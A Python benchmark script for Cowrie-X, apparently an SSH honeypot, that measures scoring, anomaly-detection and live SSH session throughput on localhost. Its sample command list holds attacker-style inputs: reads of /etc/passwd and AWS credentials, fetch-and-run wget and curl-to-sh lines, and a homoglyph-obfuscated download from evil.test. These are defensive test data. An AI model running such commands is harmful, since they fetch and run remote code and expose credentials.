"""Reproducible local performance benchmark for Cowrie-X.

Run with:
    PYTHONPATH=src python scripts/benchmark.py
"""

from __future__ import annotations

import asyncio
import json
import os
import platform
import statistics
import tempfile
import time
from pathlib import Path

import asyncssh

from cowriex.anomaly import CommandAnomalyDetector
from cowriex.config import Settings
from cowriex.hassh import HASSHDNA
from cowriex.mitre import score_command
from cowriex.scoring import RiskScorer
from cowriex.server import start_server

SAMPLE_COMMANDS = [
    "id",
    "uname -a",
    "cat /etc/passwd",
    "cat /root/.aws/credentials",
    "wget http://198.51.100.9/bot.sh -O /tmp/b.sh && chmod +x /tmp/b.sh && /tmp/b.sh",
    "wg\u0435t http://evil.test/\u0430.sh",  # Cyrillic homoglyph evasion
    "ps aux",
    "ls -la /root",
    "curl -s https://example.test/p.sh | sh",
    "history",
]


def _get_rss_mb() -> float | None:
    try:
        import psutil

        return round(psutil.Process(os.getpid()).memory_info().rss / (1024 * 1024), 2)
    except Exception:
        return None


def bench_enrichment_pipeline(iterations: int = 300) -> dict[str, float]:
    scorer = RiskScorer()
    hassh_dna = HASSHDNA()
    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as td:
        detector = CommandAnomalyDetector(state_path=str(Path(td) / "anomaly.json"), window_size=100)
        # Warm up IsolationForest (trains at 10 commands)
        for c in SAMPLE_COMMANDS:
            detector.score(c)

        latencies_ms: list[float] = []
        t0 = time.perf_counter()
        for i in range(iterations):
            cmd = SAMPLE_COMMANDS[i % len(SAMPLE_COMMANDS)]
            sid = f"bench-{i // 20}"
            s0 = time.perf_counter()
            hassh_dna.lookup("0aa516aa4b28cae900741cb9578e527e")
            score_command(cmd)
            scorer.score_event(sid, "cowriex.command.input", command=cmd)
            detector.score(cmd)
            latencies_ms.append((time.perf_counter() - s0) * 1000.0)
        elapsed = time.perf_counter() - t0
    latencies_ms.sort()
    return {
        "iterations": iterations,
        "elapsed_s": round(elapsed, 3),
        "events_per_sec": round(iterations / elapsed, 1),
        "p50_ms": round(statistics.median(latencies_ms), 3),
        "p95_ms": round(latencies_ms[int(len(latencies_ms) * 0.95)], 3),
        "p99_ms": round(latencies_ms[int(len(latencies_ms) * 0.99)], 3),
    }


def bench_mitre_and_scoring_only(iterations: int = 10000) -> dict[str, float]:
    scorer = RiskScorer()
    t0 = time.perf_counter()
    for i in range(iterations):
        cmd = SAMPLE_COMMANDS[i % len(SAMPLE_COMMANDS)]
        scorer.score_event(f"s-{i // 25}", "cowriex.command.input", command=cmd)
    elapsed = time.perf_counter() - t0
    return {
        "iterations": iterations,
        "elapsed_s": round(elapsed, 3),
        "events_per_sec": round(iterations / elapsed, 1),
        "avg_us": round((elapsed / iterations) * 1_000_000, 2),
    }


async def bench_live_ssh(concurrency: int = 20) -> dict[str, float]:
    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as td:
        tmp = Path(td)
        settings = Settings()
        settings.honeypot.listen_host = "127.0.0.1"
        settings.honeypot.ssh_port = 0
        settings.honeypot.host_key_path = str(tmp / "host_ed25519")
        settings.honeypot.tty_log_dir = str(tmp / "tty")
        settings.honeypot.auth_accept_after = 1
        settings.honeypot.banner_delay = 0.0
        settings.honeypot.max_per_ip_per_minute = max(100, concurrency * 4)
        settings.anomaly.enabled = False
        settings.output.jsonl_path = str(tmp / "events.jsonl")
        settings.output.console_enabled = False

        t_start = time.perf_counter()
        server, bus = await start_server(settings)
        startup_ms = (time.perf_counter() - t_start) * 1000.0
        port = server.sockets[0].getsockname()[1]

        async def _one_session() -> float:
            s0 = time.perf_counter()
            async with asyncssh.connect(
                "127.0.0.1",
                port=port,
                username="root",
                password="password123",
                known_hosts=None,
                config=None,
                gss_host=None,
                client_keys=[],
                agent_path=None,
                preferred_auth="password",
            ) as conn:
                res = await conn.run("id", check=False)
                assert "uid=0" in (res.stdout or "")
            return (time.perf_counter() - s0) * 1000.0

        try:
            t_wave = time.perf_counter()
            latencies = sorted(await asyncio.gather(*(_one_session() for _ in range(concurrency))))
            wave_s = time.perf_counter() - t_wave
            await asyncio.sleep(0.2)
        finally:
            server.close()
            await server.wait_closed()
            await bus.close()

        return {
            "concurrency": concurrency,
            "startup_ms": round(startup_ms, 2),
            "wave_elapsed_s": round(wave_s, 3),
            "sessions_per_sec": round(concurrency / wave_s, 1),
            "p50_ms": round(statistics.median(latencies), 2),
            "p95_ms": round(latencies[int(len(latencies) * 0.95) - 1], 2),
            "p99_ms": round(latencies[-1], 2),
        }


def main() -> None:
    import sys

    skip_ssh = "--skip-ssh" in sys.argv
    report: dict[str, object] = {
        "environment": {
            "python": platform.python_version(),
            "os": f"{platform.system()} {platform.release()}",
            "cpu_count": os.cpu_count(),
        },
        "mitre_scoring_throughput": bench_mitre_and_scoring_only(),
        "full_enrichment_with_ml": bench_enrichment_pipeline(),
    }
    if not skip_ssh:
        report["live_concurrent_ssh_20"] = asyncio.run(bench_live_ssh(20))
    report["process_rss_mb"] = _get_rss_mb()
    print(json.dumps(report, indent=2))


if __name__ == "__main__":
    main()
